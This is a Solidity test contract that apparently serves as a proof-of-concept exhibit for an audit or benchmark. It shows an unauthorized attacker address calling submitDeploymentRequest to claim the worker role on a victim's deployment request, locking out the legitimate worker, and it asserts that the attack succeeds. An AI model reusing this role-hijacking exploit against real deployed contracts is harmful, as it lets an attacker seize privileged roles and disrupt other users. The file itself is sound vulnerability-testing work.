// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_213_L01_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xBAD);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        nft.mint(VICTIM, 1);
        nft.mint(VICTIM, 2);

        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createAgentRequest(pid1, 1);

        vm.prank(workerAddress);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid1, req1)
        );
        assertTrue(okBefore, "worker could not claim before attack");

        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createAgentRequest(pid2, 2);

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        (, address claimedWorker) = blueprint.requestDeploymentStatus(req2);
        assertEq(claimedWorker, ATTACKER, "attacker did not claim worker role");

        vm.prank(workerAddress);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid2, req2)
        );
        assertFalse(okAfter, "legitimate worker still able to claim");
    }

    function _createAgentRequest(bytes32 pid, uint256 tokenId) private returns (bytes32 req) {
        vm.prank(VICTIM);
        req = blueprint.createAgentWithNFT(pid, "proposal", address(0), "server", tokenId);
    }
}
